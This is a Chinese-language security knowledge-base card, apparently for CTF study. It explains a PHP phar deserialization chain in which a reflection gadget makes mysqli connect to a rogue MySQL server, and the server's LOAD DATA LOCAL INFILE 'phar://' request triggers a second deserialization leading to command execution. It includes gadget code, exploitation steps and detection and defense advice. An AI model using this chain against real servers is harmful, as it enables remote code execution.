---
id: web-php-deserialization-reflection-three-slot-mysqli-rogue-mysql-phar
title: 反序列化反射三段调用 gadget：ReflectionClass::newInstanceArgs + ReflectionMethod::invoke×3 构造 mysqli init/real_connect/query，接 Rogue MySQL 的 LOAD DATA LOCAL INFILE 触发二次 phar 反序列化
type: scenario
domain: web
path: web/php/deserialization
technique: phar-deser-reflection-three-slot-mysqli-rogue-mysql
tags:
- php
- deserialization
- phar
- reflection
- mysqli
- rogue-mysql
- local-infile
- pop-chain
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1279
  verified_at: '2026-12-15T00:59:31+08:00'
  notes: 已对照原文与图06核对：admin.php 反射三段调用代码（ReflectionClass::newInstanceArgs + ReflectionMethod::invoke×3，属性 clazz/func1..3/arg1..3）、映射 mysqli new/init/real_connect/query、LOAD DATA LOCAL INFILE phar:// 触发（zsx 截图：mysqli_options MYSQLI_OPT_LOCAL_INFILE + easyweb 示例）及 PHP bug 77496 链接均与原文一致；原文未提受影响版本，未标注；未本机复跑。
url: /docs/web/php/deserialization/web-php-deserialization-reflection-three-slot-mysqli-rogue-mysql-phar/
draft: false
kb_aliases:
- 反射三段调用 gadget
- ReflectionMethod invoke 任意方法
- clazz func1 arg1 反射调用
- 反序列化构造 mysqli 连接
- Rogue MySQL phar 链
---

## 一句话结论

当反序列化 gadget 类用 `ReflectionClass($this->clazz)->newInstanceArgs()` 加三次 `ReflectionMethod($this->clazz, $this->funcN)->invoke($this->instance, $this->argN)` 调用任意类的方法（属性为 clazz / func1 / arg1 / func2 / arg2 / func3 / arg3）时，可让它依次执行 `new Mysqli()` → `init()` → `real_connect(攻击者 IP, …)` → `query('select 1')`，在反序列化期间向攻击者控制的 Rogue MySQL 服务端发起连接；伪造服务端随后下发 `LOAD DATA LOCAL INFILE 'phar://…'`，客户端 mysqli（mysqlnd）读取本地文件时触发第二次 phar 反序列化。

## 原理

- **反射三段调用 gadget**：题目 admin.php 的反射代码：
  ```
  $reflect = new ReflectionClass($this->clazz);
  $this->instance = $reflect->newInstanceArgs();

  $reflectionMethod = new ReflectionMethod($this->clazz, $this->func1);
  $reflectionMethod->invoke($this->instance, $this->arg1);

  $reflectionMethod = new ReflectionMethod($this->clazz, $this->func2);
  $reflectionMethod->invoke($this->instance, $this->arg2);

  $reflectionMethod = new ReflectionMethod($this->clazz, $this->func3);
  $reflectionMethod->invoke($this->instance, $this->arg3);
  ```
  对象属性 `clazz`/`func1..3`/`arg1..3` 全部可控 → 任意类实例化 + 连续 3 次任意方法调用。
- **对应到 mysqli**：这四段代码恰好映射 `$m = new mysqli(); $m->init(); $m->real_connect('ip','user','pass','db',3306); $m->query('select 1;')`（@LoRexxar 的 “Comprehensive analysis of the mysql client attack chain”）。所以当 phar metadata（或 `__wakeup`/`__destruct`）能触达这种反射调用 gadget 时，目标会主动连接攻击者的 MySQL。
- **二次 phar 触发**：@zsx 指出 MySQL 的 `LOAD DATA LOCAL INFILE` 也会触发 `php_stream_open_wrapper`（客户端读本地文件）；伪造 MySQL 服务端在认证后下发 0xFB 包、文件名设为 `phar://...`，客户端读取该文件时再次进入 phar wrapper → 第二次 metadata 反序列化（PHP < 8.0 自动）。
- **完整链**：phar 反序列化 → 反射 gadget → mysqli real_connect 到 Rogue MySQL → 服务端发 `LOAD DATA LOCAL INFILE 'phar://...'` → 客户端 mysqlnd 打开 phar → 第二段反序列化 gadget 执行命令（如 `__wakeup` 里 `system`）。
- **Bonus（PHP bug 77496）**：原文给的链接 `mysqli->real_connect() overwrites MYSQLI_OPT_LOCAL_INFILE setting` —— 即便连接前用 `mysqli_options` 设过 `MYSQLI_OPT_LOCAL_INFILE`，`real_connect` 时该设置也会被覆盖（原文未展开，提示想靠 mysqli_options 关闭 local infile 未必生效）。

## 触发条件

- 存在反序列化入口（phar:// 触发或其他 unserialize），且 gadget 类可被构造出上述反射调用（clazz/func/arg 可控）。
- PHP 使用 mysqlnd 驱动，客户端允许 LOCAL INFILE（`mysqli_options($m, MYSQLI_OPT_LOCAL_INFILE, true)` 或 `mysqli.allow_local_infile=On`）。
- 攻击者可运行伪造 MySQL 服务端并能被目标连接（第一段 real_connect 的目标即攻击者 IP/端口）。
- 能放置含恶意 metadata 的 phar 文件并在第二次触发时被读到；PHP < 8.0（metadata 自动反序列化）。

## 利用步骤

1. 构造第一段 phar：metadata 为反射 gadget 对象，clazz=`Mysqli`、func1=`init`、func2=`real_connect`（arg2 为连接参数，形式按题目 `invoke` 的参数组织）、func3=`query`、arg3=`select 1`。
2. 把 phar 放到目标服务器已知路径，通过起点（文件函数/上传/包含等）触发 phar 反序列化。
3. 第一段反序列化执行反射 gadget → 目标连接攻击者 Rogue MySQL。
4. 伪造服务端完成握手与认证回包，在客户端 query 时发送 0xFB LOCAL INFILE 包，文件名为 `phar://<路径>/x`。
5. 客户端读取 phar 触发第二段反序列化，gadget 执行（如 system / 写马）。

## PoC

```php
// 题目 admin.php 的反射三段调用（gadget）
$reflect = new ReflectionClass($this->clazz);
$this->instance = $reflect->newInstanceArgs();
$reflectionMethod = new ReflectionMethod($this->clazz, $this->func1);
$reflectionMethod->invoke($this->instance, $this->arg1);
$reflectionMethod = new ReflectionMethod($this->clazz, $this->func2);
$reflectionMethod->invoke($this->instance, $this->arg2);
$reflectionMethod = new ReflectionMethod($this->clazz, $this->func3);
$reflectionMethod->invoke($this->instance, $this->arg3);
```

```php
// 对应的 mysqli 调用序列
$m = new mysqli();
$m->init();
$m->real_connect('ip','select 1','select 1','select 1',3306);
$m->query('select 1;');
```

```php
// @zsx 文章中 LOAD DATA LOCAL INFILE 触发（客户端读 phar）
$m = mysqli_init();
mysqli_options($m, MYSQLI_OPT_LOCAL_INFILE, true);
$s = mysqli_real_connect($m, 'localhost', 'root', '123456', 'easyweb', 3306);
$p = mysqli_query($m, 'LOAD DATA LOCAL INFILE \'phar://test.phar/test\' INTO TABLE a LINES TERMINATED BY \'\r\n\'');
```

## 变体与关联

- **变体**：反射 gadget 可指向任意类/方法（不必 mysqli）；`real_connect` 需要多参时，需看题目 gadget 的 `invoke` 是否展开数组参数（`invokeArgs`）或改调单参方法。
- **关联卡片**：[[web-php-deserialization-mysql-local-infile-phar-trigger-rogue-server]]（LOAD DATA LOCAL INFILE phar 触发与 0xFB 包的完整机制）、[[web-php-deserialization-phar-sourcechain-zip-pgsql-sinks]]、[[web-php-deserialization-call-variable-class-method-reflection-invokeargs]]（另一种可变类/方法反射 sink）、[[web-php-reflectionclass-newinstanceargs-imagick-msl-webshell]]（ReflectionClass::newInstanceArgs 任意实例化）。
- **边界**：需 PHP mysqlnd；PHP 8.0+ 无 metadata 自动反序列化；原文 `invoke($instance, $arg)` 只传单个参数，而示例的 `real_connect` 有 5 个参数，实际题目实现（数组参数/invokeArgs）以源码为准。

## 检测与防御

- **检测**：反序列化输入中出现 `ReflectionClass`/`ReflectionMethod`/`Mysqli` 等类名；出站 MySQL 连接指向非预期地址；MySQL 服务端下发 LOCAL INFILE（0xFB）且文件名为 phar 路径。
- **防御**：禁止从用户输入反序列化（`allowed_classes` 白名单、禁止 phar wrapper）；禁用 LOCAL INFILE（`mysqli.allow_local_infile=Off`，注意 bug 77496 下 mysqli_options 设置可能被覆盖）；数据库连接地址不可被用户控制、限制出站 3306；升级 PHP 8.0+。
